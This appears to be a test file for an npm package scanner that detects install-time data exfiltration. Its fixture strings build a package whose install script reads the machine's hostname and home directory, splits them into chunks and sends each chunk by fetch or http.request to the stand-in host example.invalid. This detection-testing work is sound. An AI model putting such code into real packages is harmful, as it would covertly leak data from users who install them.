import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { formatStartupFlow } from '../src/cli/review-options.js';
import { getLocale, setLocale } from '../src/cli/i18n.js';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// These strings are parser fixtures. They are never loaded, evaluated or sent.
const filePath = 'package/example.cjs';
const setup = [
  'const sys=require("os"), form=require("querystring"), http=require("node:http");',
  'const a=sys.hostname(), b=sys.homedir();',
  'const source=a+"-"+b;',
  'const blocks=source.match(/[\\s\\S]{1,8}/g);',
].join('\n') + '\n';
const url = '"https://example.invalid/demo"';
const post = (value: string) => 'fetch('+url+',{method:"POST",body:'+value+'});';
const loop = (body: string) => 'for (const part of blocks) {\n'+body+'\n}';
const request = [
  'const payload=form.encode({field:part,mode:"sample"});',
  'const opt={host:"example.invalid",method:"PUT",headers:{"content-length":payload.length}};',
  'const out=http.request(opt,()=>{});',
  'out.once("error",()=>{});',
  'out.write(payload);',
  'out.end();',
].join('\n');
const tar = (source: string) => makeTarball([
  { path:'package/package.json', content:JSON.stringify({scripts:{install:'node example.cjs'}}) },
  { path:filePath, content:source },
]);
function check(source: string) {
  const scan = analyzePackageTarball(tar(source));
  assert.equal(scan.summary.startupAnalysis?.parsedFiles, 1, source);
  return scan.findings.find(x => x.ruleId === 'content-startup-data-flow')?.startupFlow;
}

describe('complete partition traversal at startup', () => {
  it('records split, iteration, sink and original sources, without endpoint or payload', async () => {
    const source = setup+loop(request);
    const result = check(source);
    assert.deepEqual(result, {
      phase:'install',startupPath:[filePath],destination:'external',
      inputs:[{kind:'hostname',filePath,line:2},{kind:'directory',filePath,line:2}],
      chunks:{split:{filePath,line:4},loop:{filePath,line:5},client:'node:http',encoding:'form'},
      sink:{filePath,line:10,kind:'http'},
    });
    assert.deepEqual(await scanPackageTarball(tar(source)),analyzePackageTarball(tar(source)));
    const prev = getLocale();
    try {
      for (const locale of ['zh','en'] as const) {
        setLocale(locale);
        const text = formatStartupFlow(result!);
        assert.match(text,/example\.cjs:4.*example\.cjs:5.*form.*node:http/);
        assert.doesNotMatch(text+JSON.stringify(result),/example\.invalid|payload|sample|field|content-length|review\./);
      }
    } finally { setLocale(prev); }
  });

  it('resolves complete text, JSON and form bodies at one request per element', () => {
    for (const [src,encoding] of [
      [post('part'),'text'],[post('JSON.stringify({field:part})'),'json'],
      ['const x=part;const y=form.stringify({x});'+post('y'),'form'],
      ['const out=http.request("http://sample.invalid",{method:"PATCH"});out.end(part,"utf8");','text'],
    ]) {
      for (const regex of ['/[\\s\\S]{1,2}/g','/[\\S\\s]{1,8}/gu','/.{1,5}/gs','/[^]{1,999}/g']) {
        const source = setup.replace('/[\\s\\S]{1,8}/g',regex)+loop(src);
        assert.equal(check(source)?.chunks?.encoding,encoding,source);
      }
    }
    assert.equal(check(setup.replace('a+"-"+b','JSON.stringify({a,b})')+loop(post('part')))?.chunks?.client,'fetch');
  });

  it('cannot project whole inputs onto one element, a filter or a prefix', () => {
    for (const regex of ['/.{1,8}/g','/[a-z]{1,8}/g','/[\\s\\S]{1,8}/','/[\\s\\S]{2,8}/g',
      '/[\\s\\S]{1,8}?/g','/[\\s\\S]{0,8}/g','/[\\s\\S]{1,8}/gy','rx']) {
      assert.equal(check(setup.replace('/[\\s\\S]{1,8}/g',regex)+loop(post('part'))), undefined,regex);
    }
    for (const tail of [
      post('blocks[0]'),post('blocks'),loop('if(flag)break;'+post('part')),
      loop(post('part')+'break;'),loop('if(flag)continue;'+post('part')),
      loop('if(flag)'+post('part')),loop('custom(part);'+post('part')),loop(post('part.slice(0,1)')),
      'blocks.pop();'+loop(post('part')), 'const alias=blocks;alias[0]="fixed";'+loop(post('part')),
      'const ref=blocks;delete ref[1];'+loop(post('part')), 'if(flag)blocks.length=0;'+loop(post('part')),
      'change(blocks);'+loop(post('part')), 'if(flag)blocks.splice(1);'+loop(post('part')),
      'blocks.forEach(part=>'+post('part').slice(0,-1)+');',loop(post('part')).replace('const part','let part'),
      loop(post('JSON.stringify({field:part},[])')),loop(post('form.encode({field:part,field:"fixed"})')),
      loop(post('JSON.stringify({field:part,toJSON(){return {}}})')),loop(post('form.encode({nest:{part}})')),
      loop('const send=fetch;const fetch=mock;send('+url+',{method:"POST",body:part});'),
    ]) assert.equal(check(setup+tail),undefined,tail);
    assert.equal(check(setup.replace('a+"-"+b','a+"-"')+loop(post('part'))),undefined);
    assert.equal(check(setup.replace('a+"-"+b','String({a,b})')+loop(post('part'))),undefined);
  });

  it('rejects a local or changing endpoint, uncommitted write and substituted clients', () => {
    for (const src of [
      request.replace('example.invalid','127.0.0.1'), request.replace('"example.invalid"','unknown'),
      request.replace('"example.invalid"','part'),request.replace('out.write(payload)','out.write("fixed")'),
      request.replace('out.end();',''),request.replace('out.end();','out.abort();'),
      request.replace('out.write(payload);','out.end();out.write(payload);'),
      request.replace('payload.length','0'),request.replace('payload.length','part.length'),
      request.replace('http.request','fake.request'),request.replace('form.encode','fake.encode'),
      request.replace('out.write(payload);','const send=out.write;send(payload);'),
      post('part').replace('POST','GET'),post('part').replace('example.invalid','localhost'),
      post('part').replace('fetch','client.fetch'), post('part')+post('part'),
    ]) assert.equal(check(setup+loop(src)),undefined,src);
    assert.equal(check(setup+'http.request=mock;'+loop(request)),undefined);
    assert.equal(check(setup+'const t=form;t.encode=mock;'+loop(request)),undefined);
  });
});
